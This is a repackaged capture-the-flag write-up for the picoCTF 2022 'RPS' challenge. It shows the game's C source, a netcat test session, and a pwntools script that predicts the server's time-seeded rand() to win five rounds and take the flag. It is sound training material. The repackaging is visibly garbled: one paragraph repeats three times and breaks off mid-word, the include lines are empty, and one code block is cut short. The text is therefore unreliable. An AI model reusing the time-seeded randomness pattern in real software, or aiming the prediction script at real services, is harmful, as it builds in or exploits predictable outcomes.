# RPS

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CEAD46CCED0D92C2`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2022/Binary_Exploitation/RPS.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2022/Binary_Exploitation/RPS.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/293

## Concept

Challenge link: https://learn.cylabacademy.org/library/293

## Objective

Reproduce the documented solution for RPS and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Study the source code
- Study the source code (command 2)
- Study the source code (command 3)

## Tools

netcat, python, pwntools

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/293

**Expected:** Level: Medium
Points: 200
Tags: picoCTF 2022, Binary Exploitation
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: WILL HONG

Description:
Here's a program that plays rock, paper, scissors against you. 
I hear something good happens if you win 5 times in a row.

Connect to the program with netcat:
$ nc saturn.picoctf.net 62039

The program's source code with the flag redacted can be downloaded here.
 
Hints:
1. How does the program check if you won?

### exploitation: Study the source code

Let's start by studying the C source code. The main function of the program look like this (including the global declarations and excluding some empty lines) Nothing much interesting here except that if we win 5 times we get the flag. The play function looks like this At the beginning of the function we see that the seed is initialized with the current time, srand(time(0));. Later on the program chooses a move with int computer_turn = rand() % 3;. That is *not* random and we can easily setup a p

```c
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 

#define WAIT 60

static const char* flag = "[REDACTED]";

char* hands[3] = {"rock", "paper", "scissors"};
char* loses[3] = {"paper", "scissors", "rock"};
int wins = 0;

int main () {
  char input[3] = {'\0'};
  int command;
  int r;

  puts("Welcome challenger to the game of Rock, Paper, Scissors");
  puts("For anyone that beats me 5 times in a row, I will offer up a flag I found");
  puts("Are you ready?");
  
  while (true) {
    puts("Type '1' to play a game");
    puts("Type '2' to exit the program");
    r = tgetinput(input, 3);
    // Timeout on user input
    if(r == -3)
    {
      printf("Goodbye!\n");
      exit(0);
    }
    
    if ((command = strtol(input, NULL, 10)) == 0) {
      puts("Please put in a valid number");
      
    } else if (command == 1) {
      printf("\n\n");
      if (play()) {
        wins++;
      } else {
        wins = 0;
      }

      if (wins >= 5) {
        puts("Congrats, here's the flag!");
        puts(flag);
      }
    } else if (command == 2) {
      return 0;
    } else {
      puts("Please type either 1 or 2");
    }
  }

  return 0;
}
```

**Expected:** we see that the seed is initialized with the current time, srand(time(0));.

### exploitation: Study the source code (command 2)

Let's start by studying the C source code. The main function of the program look like this (including the global declarations and excluding some empty lines) Nothing much interesting here except that if we win 5 times we get the flag. The play function looks like this At the beginning of the function we see that the seed is initialized with the current time, srand(time(0));. Later on the program chooses a move with int computer_turn = rand() % 3;. That is *not* random and we can easily setup a p

```c
if (wins >= 5) {
        puts("Congrats, here's the flag!");
        put
```

**Expected:** we see that the seed is initialized with the current time, srand(time(0));.

### exploitation: Study the source code (command 3)

Let's start by studying the C source code. The main function of the program look like this (including the global declarations and excluding some empty lines) Nothing much interesting here except that if we win 5 times we get the flag. The play function looks like this At the beginning of the function we see that the seed is initialized with the current time, srand(time(0));. Later on the program chooses a move with int computer_turn = rand() % 3;. That is *not* random and we can easily setup a p

```c
bool play () {
  char player_turn[100];
  srand(time(0));
  int r;

  printf("Please make your selection (rock/paper/scissors):\n");
  r = tgetinput(player_turn, 100);
  // Timeout on user input
  if(r == -3)
  {
    printf("Goodbye!\n");
    exit(0);
  }

  int computer_turn = rand() % 3;
  printf("You played: %s\n", player_turn);
  printf("The computer played: %s\n", hands[computer_turn]);

  if (strstr(player_turn, loses[computer_turn])) {
    puts("You win! Play again?");
    return true;
  } else {
    puts("Seems like you didn't win this time. Play again?");
    return false;
  }
}
```

**Expected:** we see that the seed is initialized with the current time, srand(time(0));.

### analysis: Do a test run

Before we put together a script that predicts the choices, let's do a test run of the server

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/RPS]
└─$ nc saturn.picoctf.net 62039
Welcome challenger to the game of Rock, Paper, Scissors
For anyone that beats me 5 times in a row, I will offer up a flag I found
Are you ready?
Type '1' to play a game
Type '2' to exit the program
1
1

Please make your selection (rock/paper/scissors):
paper
paper
You played: paper
The computer played: rock
You win! Play again?
Type '1' to play a game
Type '2' to exit the program
1
1

Please make your selection (rock/paper/scissors):
rock
rock
You played: rock
The computer played: paper
Seems like you didn't win this time. Play again?
Type '1' to play a game
Type '2' to exit the program
2
2
```

### exploitation: Create an exploit script

Now let's write an exploit in Python with the help of pwntools and ctypes

```python
from pwn import *
from time import time
from ctypes import CDLL

SERVER = 'saturn.picoctf.net'
PORT = 62039

# Set output level (critical, error, warning, info (default), debug)
context.log_level = "info"

io = remote(SERVER, PORT)
libc = CDLL('/lib/x86_64-linux-gnu/libc.so.6')

hands = ["rock", "paper", "scissors"]
    
for i in range(5):
    log.info(f"Game turn #{i+1}")
    io.recvuntil(b'program')
    io.sendline(b'1')
    
    # Predict computer's choice
    libc.srand(int(time()))
    computer_turn = libc.rand() % 3   
    
    # Calculate winning move
    if hands[computer_turn] == "rock":
        payload = b'paper'
    elif hands[computer_turn] == "paper":
        payload = b'scissors'
    elif hands[computer_turn] == "scissors":
        payload = b'rock'
        
    # Submit our winning move
    io.recvuntil(b':')
    io.sendline(payload)
    
# Get the flag
junk = io.recvuntil(b'flag!\r\n')
flag = io.recvuntilS(b'}\r\n')
log.warn(flag)
io.close()
```

### flag_recovery: Connect to the server and get the flag

Finally, let's exploit and get the flag For additional information, please see the references below.

**Expected:** ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/RPS]
└─$ ~/python_venvs/pwntools/bin/python rps_exploit.py
[+] Opening connection to saturn.picoctf.net on port 62039: Done
[*] Game turn #1
[*] Game turn #2
[*] Game turn #3
[*] Game turn #4
[*] Game turn #5
[!] <REDACTED_FLAG>
[*] Closed connection to saturn.picoctf.net port 62039

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2022/Binary_Exploitation/RPS.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2022/Binary_Exploitation/RPS.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
